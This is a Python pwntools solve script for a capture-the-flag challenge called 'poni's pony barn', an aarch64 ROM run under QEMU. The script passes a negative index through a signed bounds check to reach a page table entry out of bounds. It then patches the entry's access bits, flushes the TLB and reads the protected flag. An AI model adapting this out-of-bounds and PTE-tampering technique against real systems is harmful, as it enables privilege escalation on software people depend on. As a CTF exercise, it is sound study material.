Script for solving the challenge:

```py
#!/usr/bin/env python3
"""
solve.py - poni's pony barn

n = 0xF000000000000111 passes `n >= 256` (negative).
n * 16 shifts out the F → offset 0x1110.
barn[n].magic = 0x40020000 + 0x1110 + 8 = 0x40021118 = L3[35] = flag PTE.
"""
from pwn import *
context.log_level = "info"

FLAG_ADDR = 0x40023000
OOB_INDEX = 0xF000000000000111

def start():
    if args.REMOTE:
        return remote("0", 1337)
    return process(["qemu-system-aarch64","-M","virt","-cpu","cortex-a53",
                     "-m","128M","-nographic","-nic","none","-kernel","rom.elf"])

def menu(p): p.recvuntil(b"choose: ")

def select_pony(p, idx):
    menu(p)
    p.sendline(b"1")
    p.recvuntil(b"(0-255): ")
    p.sendline(f"0x{idx:x}".encode())
    p.recvuntil(b"picked a pony!")

def read_magic(p):
    menu(p)
    p.sendline(b"6")
    p.recvuntil(b"VAL:")
    return int(p.recvuntil(b"\n").strip(), 16)

def write_magic(p, val):
    menu(p)
    p.sendline(b"7")
    p.recvuntil(b"magic number: ")
    p.sendline(f"0x{val:x}".encode())
    p.recvuntil(b"DONE")

def peek(p, addr):
    menu(p)
    p.sendline(b"8")
    p.recvuntil(b"where to look: ")
    p.sendline(f"0x{addr:x}".encode())
    resp = p.recvuntil([b"VAL:", b"FAULT"])
    if b"FAULT" in resp: return None
    return int(p.recvuntil(b"\n").strip().split()[0], 16)

def sparkle(p):
    menu(p)
    p.sendline(b"9")
    p.recvuntil(b"DONE")

def main():
    p = start()
    p.recvuntil(b"pony barn!")

    val = peek(p, FLAG_ADDR)
    assert val is None
    log.info("flag page faults, good")

    select_pony(p, OOB_INDEX)
    log.info(f"selected pony 0x{OOB_INDEX:x}")

    pte = read_magic(p)
    log.info(f"L3[35] = {pte:#018x}  AP={((pte>>6)&3):#04b}")

    new_pte = pte | (1 << 6)
    write_magic(p, new_pte)
    log.success("PTE patched")

    sparkle(p)
    log.success("TLB flushed")

    flag = b""
    for off in range(0, 48, 8):
        val = peek(p, FLAG_ADDR + off)
        if val is None:
            log.error(f"fault at {FLAG_ADDR+off:#x}")
            break
        flag += val.to_bytes(8, "little")
    log.success(f"FLAG: {flag.split(b'\\x00')[0].decode()}")
    p.close()

if __name__ == "__main__":
    main()
```